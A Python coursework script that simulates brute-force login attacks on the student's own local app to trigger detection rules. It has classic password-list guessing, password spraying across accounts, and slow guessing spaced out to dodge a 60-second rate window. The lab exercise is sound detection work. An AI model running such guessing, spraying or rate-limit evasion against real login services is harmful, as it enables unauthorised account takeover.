"""
brute_force.py  —  Brute-force login attack simulation (Habiba)
Course: Data Privacy (CSCN26H)

Attacks our OWN app at 127.0.0.1 so we can test detection and hardening.
Three modes, one per detection rule:

    python brute_force.py                 # classic: many passwords vs ONE account
    python brute_force.py habiba          #   (optionally name the account)
    python brute_force.py --spray         # ONE password vs MANY accounts  (spraying)
    python brute_force.py --slow          # ONE account, guesses spread out (slow)

Normal (classic) mode trips rule_brute_force (5 failures in 60s).
--spray trips rule_brute_force_spray (3+ accounts from one IP in 5 min).
--slow  trips rule_brute_force_slow  (10+ failures for one account in 1 hour),
        but uses short gaps by default so the demo does not take an hour.
"""
import argparse
import sys
import time

import requests

BASE = "http://127.0.0.1:5000"

PASSWORDS = ["123456", "password", "admin", "qwerty", "111111",
             "iloveyou", "000000", "welcome", "monkey", "abc123",
             "habiba123", "youssef123", "alyaa123", "admin123"]

ACCOUNTS = ["habiba", "youssef", "alyaa", "admin"]


def try_login(session, username, password):
    """Return True if the login succeeded (302 redirect)."""
    r = session.post(f"{BASE}/login",
                     data={"username": username, "password": password},
                     allow_redirects=False)
    return r.status_code == 302


def classic(username):
    print(f"Brute-forcing account: {username}")
    session = requests.Session()
    found = None
    for i, pw in enumerate(PASSWORDS, 1):
        if try_login(session, username, pw):
            print(f"[{i}] trying '{pw}' ... SUCCESS")
            found = pw
            break
        print(f"[{i}] trying '{pw}' ... fail")
        time.sleep(0.05)
    print("-" * 40)
    print(f"PASSWORD CRACKED: {found}" if found else "Password not found in list.")


def spray(password):
    """One password against many accounts - stays under the per-account limit."""
    print(f"Password spraying: trying '{password}' against {len(ACCOUNTS)} accounts")
    session = requests.Session()
    for i, user in enumerate(ACCOUNTS, 1):
        ok = try_login(session, user, password)
        print(f"[{i}] {user:<10} ... {'SUCCESS' if ok else 'fail'}")
        time.sleep(0.05)
    print("-" * 40)
    print("Done. No single account hit 5 failures, so only the spray rule should fire.")


def slow(username, gap, rounds):
    """Many failures for one account, spaced out to dodge the 5-in-60s window."""
    print(f"Slow brute force: {rounds} wrong guesses for '{username}', {gap}s apart")
    session = requests.Session()
    for i in range(1, rounds + 1):
        try_login(session, username, f"wrongpw{i}")
        print(f"[{i}] wrong guess ... fail")
        if i < rounds:
            time.sleep(gap)
    print("-" * 40)
    print(f"Done. {rounds} failures over about {gap * (rounds - 1)}s "
          f"- too slow for the 60s rule, caught by the slow rule.")


def main():
    ap = argparse.ArgumentParser(description="Brute-force login attack simulation")
    ap.add_argument("username", nargs="?", default="habiba",
                    help="account to attack in classic/slow mode (default: habiba)")
    ap.add_argument("--spray", action="store_true",
                    help="one password against many accounts (credential spraying)")
    ap.add_argument("--slow", action="store_true",
                    help="many spaced-out failures for one account (slow brute force)")
    ap.add_argument("--password", default="123456", help="password to spray (with --spray)")
    ap.add_argument("--gap", type=float, default=2.0,
                    help="seconds between guesses in --slow mode (default: 2)")
    ap.add_argument("--rounds", type=int, default=10,
                    help="number of guesses in --slow mode (default: 10)")
    args = ap.parse_args()

    try:
        if args.spray:
            spray(args.password)
        elif args.slow:
            slow(args.username, args.gap, args.rounds)
        else:
            classic(args.username)
    except requests.exceptions.ConnectionError:
        print("[!] Could not reach the app at 127.0.0.1:5000 - is 'python app.py' running?")
        sys.exit(1)


if __name__ == "__main__":
    main()
